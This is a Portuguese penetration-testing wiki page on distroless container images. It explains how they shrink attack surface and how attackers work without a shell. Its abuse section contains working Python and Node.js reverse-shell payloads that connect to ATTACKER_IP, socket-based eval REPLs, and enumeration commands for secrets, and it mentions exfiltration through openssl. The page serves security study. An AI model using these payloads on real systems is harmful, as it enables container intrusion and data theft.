# <span class="translation-source-anchor" id="distroless-containers"></span>Contêineres Distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Visão geral

Uma imagem de contêiner **distroless** inclui os **componentes de runtime mínimos necessários para executar uma aplicação específica**, removendo intencionalmente as ferramentas comuns de uma distribuição, como gerenciadores de pacotes, shells e grandes conjuntos de utilitários genéricos do espaço do usuário. Na prática, as imagens distroless geralmente contêm apenas o binário ou o runtime da aplicação, suas bibliotecas compartilhadas, conjuntos de certificados e uma estrutura de sistema de arquivos muito pequena. <sup>[[1]](#references)</sup>

A ideia não é que distroless seja um novo mecanismo primitivo de isolamento do kernel. Distroless é uma **estratégia de design de imagem**. Ela altera o que está disponível **dentro** do sistema de arquivos do contêiner, não a forma como o kernel isola o contêiner. Essa distinção é importante porque distroless fortalece o ambiente principalmente ao reduzir o que um invasor pode usar depois de obter execução de código. Ela não substitui namespaces, seccomp, capacidades, AppArmor, SELinux nem qualquer outro mecanismo de isolamento em runtime.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Por que Distroless Existe

As imagens distroless são usadas principalmente para reduzir:

- o tamanho da imagem
- a complexidade operacional da imagem
- o número de pacotes e binários que podem conter vulnerabilidades
- o número de ferramentas de pós-exploração disponíveis por padrão para um invasor

Por isso, as imagens distroless são populares em implantações de aplicações em produção. Em geral, um contêiner sem shell, sem gerenciador de pacotes e quase sem ferramentas genéricas é mais fácil de avaliar operacionalmente e mais difícil de explorar de forma interativa após uma invasão.

Exemplos de famílias de imagens distroless conhecidas incluem:

- imagens distroless do Google <sup>[[1]](#references)</sup>
- imagens reforçadas/mínimas da Chainguard <sup>[[2]](#references)</sup>

Verifique a tag exata da imagem ao avaliar se uma carga de trabalho tem um shell. As [imagens de depuração Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), incluindo as variantes `:debug` e `:debug-nonroot`, incluem um shell BusyBox. Mantenha essas variantes para solucionar problemas e selecione a imagem correspondente sem depuração para cargas de trabalho de produção que devem ser executadas sem shell.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>O Que Distroless Não Significa

Um contêiner distroless **não é**:

- automaticamente sem privilégios de root
- automaticamente sem privilégios
- automaticamente somente leitura
- automaticamente protegido pelo seccomp, AppArmor ou SELinux
- automaticamente protegido contra escapes de contêiner

Ainda é possível executar uma imagem distroless com `--privileged`, compartilhamento de namespaces do host, montagens bind perigosas ou um socket de runtime montado. Nesse cenário, a imagem pode ser mínima, mas o contêiner ainda pode ser catastrófica e gravemente inseguro. O Distroless altera a **superfície de ataque do espaço de usuário**, não o **limite de confiança do kernel**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Características operacionais típicas

Quando você compromete um contêiner distroless, a primeira coisa que geralmente percebe é que as suposições comuns deixam de ser verdadeiras. Pode não haver `sh`, nem `bash`, nem `ls`, nem `id`, nem `cat` e, às vezes, nem mesmo um ambiente baseado em libc que funcione da maneira esperada pelas suas técnicas habituais. Isso afeta tanto o ataque quanto a defesa, pois a falta de ferramentas torna a depuração, a resposta a incidentes e a pós-exploração diferentes.

Os padrões mais comuns são:

- o runtime do aplicativo existe, mas pouco mais está disponível
- payloads baseados em shell falham porque não há shell
- comandos curtos comuns de enumeração falham porque faltam os binários auxiliares
- proteções do sistema de arquivos, como um rootfs somente leitura ou `noexec` em locais tmpfs graváveis, também costumam estar presentes

Essa combinação costuma levar as pessoas a falar sobre "transformar distroless em arma".

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless e pós-exploração

O principal desafio ofensivo em um ambiente distroless nem sempre é o RCE inicial. Muitas vezes, o desafio está no que vem depois. Se a carga de trabalho explorada permitir a execução de código em um runtime de linguagem como Python, Node.js, Java ou Go, talvez seja possível executar lógica arbitrária, mas não por meio dos fluxos de trabalho comuns centrados no shell, frequentes em outros alvos Linux.

Isso significa que a pós-exploração costuma seguir uma de três direções:

1. **Usar diretamente o runtime de linguagem existente** para enumerar o ambiente, abrir sockets, ler arquivos ou preparar payloads adicionais.
2. **Carregar suas próprias ferramentas na memória** se o sistema de arquivos for somente leitura ou se os locais graváveis estiverem montados com `noexec`.
3. **Abusar dos binários existentes na imagem** se o aplicativo ou suas dependências incluírem algo inesperadamente útil.

## <span class="translation-source-anchor" id="abuse"></span>Abuso

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Enumere o runtime que você já tem

Em muitos contêineres distroless não há shell, mas ainda há um runtime de aplicação. Se o alvo for um serviço Python, o Python está disponível. Se o alvo for Node.js, o Node está disponível. Isso geralmente oferece funcionalidade suficiente para enumerar arquivos, ler variáveis de ambiente, abrir shells reversos e preparar a execução em memória sem jamais invocar `/bin/sh`.

Um exemplo simples com Python:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Um exemplo simples com Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- recuperação de variáveis de ambiente, muitas vezes incluindo credenciais ou endpoints de serviço
- enumeração do sistema de arquivos sem `/bin/ls`
- identificação de caminhos graváveis e segredos montados

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Runtime interativo sem `/bin/sh`

Se a imagem não contiver `sh` nem `bash`, um shell reverso clássico baseado em shell falhará. Nesse caso, exponha uma sessão interativa no runtime da linguagem instalada em vez de iniciar um shell inexistente.

Por exemplo, este payload Python redireciona um console Python interativo por um socket:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

A abordagem equivalente em Node.js pode avaliar JavaScript recebido por um socket. É um REPL de JavaScript, não um shell do sistema operacional; as operações de sistema de arquivos, processos e rede precisam ser realizadas por meio das APIs do Node:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Ambos os exemplos exigem conectividade de saída e um interpretador disponível, e ambos fornecem apenas a funcionalidade exposta por esse interpretador.

Se a imagem incluir inesperadamente `/bin/sh`, os payloads clássicos de shell assistidos por interpretador continuam sendo úteis. Eles são apresentados separadamente porque não são realmente livres de shell:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

O padrão antigo de loop de comandos em Python também é útil quando `/bin/sh` existe, mas um PTY interativo é inconveniente. Ele é mantido aqui com sua dependência real explicitada: `subprocess.run(..., shell=True)` invoca o shell do sistema e, portanto, **não é** uma técnica sem shell.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Exemplo completo: loop de comandos em Python sem shell

Se a imagem tiver Python, mas não tiver shell algum, um REPL local de Python ainda poderá permitir a inspeção do sistema de arquivos, do ambiente e da rede:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Este loop não invoca `/bin/sh`. Ele avalia expressões e instruções Python diretamente, portanto as operações precisam usar APIs do Python em vez de comandos de shell. Dentro dessa limitação, ele ainda pode oferecer grande parte do impacto de um shell básico: enumeração do sistema de arquivos e do ambiente, acesso a dados, atividade de rede e preparação de payloads adicionais por meio do runtime instalado.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Execução de ferramentas em memória

Imagens distroless costumam ser combinadas com:

- `readOnlyRootFilesystem: true`
- tmpfs gravável, mas `noexec`, como `/dev/shm`
- ausência de ferramentas de gerenciamento de pacotes

Essa combinação torna pouco confiáveis os fluxos de trabalho clássicos de “baixar um binário para o disco e executá-lo”. Nesses casos, as técnicas de execução em memória tornam-se a principal solução.

A página dedicada a isso é:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

As técnicas mais relevantes são:

- `memfd_create` + `execve` por meio de runtimes de script <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Em um serviço Python, Node.js ou PHP, o ponto de entrada pode ser uma falha na aplicação, como injeção de template, poluição de protótipo ou avaliação insegura. Se isso permitir a execução de código dentro do processo, uma técnica com `/proc/self/mem` poderá executar um carregador sem shell nem arquivo executável no disco. Isso continua sendo execução com a identidade do processo do contêiner; para escapar do contêiner, é necessária uma vulnerabilidade distinta no runtime ou na fronteira com o host. Consulte as [técnicas para sistemas somente leitura/sem execução/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) para conhecer os pré-requisitos.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Binários existentes já presentes na imagem

Algumas imagens distroless ainda contêm binários operacionalmente necessários que podem ser úteis após uma invasão. Um exemplo observado com frequência é `openssl`, pois às vezes as aplicações precisam dele para tarefas relacionadas a criptografia ou TLS.

Um padrão de busca rápida é:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Se `openssl` estiver presente, ele poderá ser usado para:

- conexões TLS de saída
- exfiltração de dados por um canal de saída permitido
- preparação de dados de payload em blobs codificados/criptografados

O uso indevido específico depende do que está realmente instalado, mas a ideia geral é que distroless não significa “absolutamente nenhuma ferramenta”; significa “muito menos ferramentas do que em uma imagem de distribuição normal”.

## <span class="translation-source-anchor" id="checks"></span>Verificações

O objetivo dessas verificações é determinar se a imagem é realmente distroless na prática e quais binários de runtime ou auxiliares ainda estão disponíveis para a pós-exploração.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

O que chama a atenção aqui:

- Se não houver shell, mas houver um runtime como Python ou Node, a pós-exploração deverá recorrer à execução orientada pelo runtime.
- Se o sistema de arquivos raiz for somente leitura e `/dev/shm` for gravável, mas estiver marcado como `noexec`, as técnicas de execução em memória se tornam muito mais relevantes.
- Se binários auxiliares como `openssl`, `busybox` ou `java` estiverem disponíveis, eles podem oferecer funcionalidades suficientes para estabelecer acesso adicional.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Padrões do ambiente de execução

| Estilo de imagem / plataforma | Estado padrão | Comportamento típico | Enfraquecimento manual comum |
| --- | --- | --- | --- |
| Imagens no estilo distroless do Google | Userland mínimo por design | Sem shell, sem gerenciador de pacotes, apenas dependências da aplicação/ambiente de execução | adicionar camadas de depuração, shells sidecar, copiar o busybox ou ferramentas |
| Imagens mínimas da Chainguard | Userland mínimo por design | Superfície de pacotes reduzida, geralmente focada em um ambiente de execução ou serviço | usar `:latest-dev` ou variantes de depuração, copiar ferramentas durante a compilação |
| Cargas de trabalho do Kubernetes que usam imagens distroless | Depende da configuração do Pod | Distroless afeta apenas o userland; a postura de segurança do Pod ainda depende da especificação do Pod e dos padrões do ambiente de execução | adicionar contêineres de depuração efêmeros, montagens do host, configurações privilegiadas do Pod |
| Docker / Podman executando imagens distroless | Depende das opções de execução | Sistema de arquivos mínimo, mas a segurança do ambiente de execução ainda depende das opções e da configuração do daemon | `--privileged`, compartilhamento de namespaces do host, montagens do socket do ambiente de execução, montagens vinculadas do host com permissão de escrita |

O ponto principal é que distroless é uma **propriedade da imagem**, não uma proteção em tempo de execução. Seu valor vem de reduzir o que está disponível no sistema de arquivos após uma invasão. Compilações em vários estágios são uma forma comum de manter as ferramentas de compilação fora da imagem final. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Páginas relacionadas

Para contornar restrições do sistema de arquivos e da execução em memória, algo comumente necessário em ambientes distroless:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Para abusos do runtime de contêiner, de sockets e de montagens, que ainda se aplicam a cargas de trabalho distroless:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [GoogleContainerTools - imagens de contêiner Distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Documentação do Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - página de manual do Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
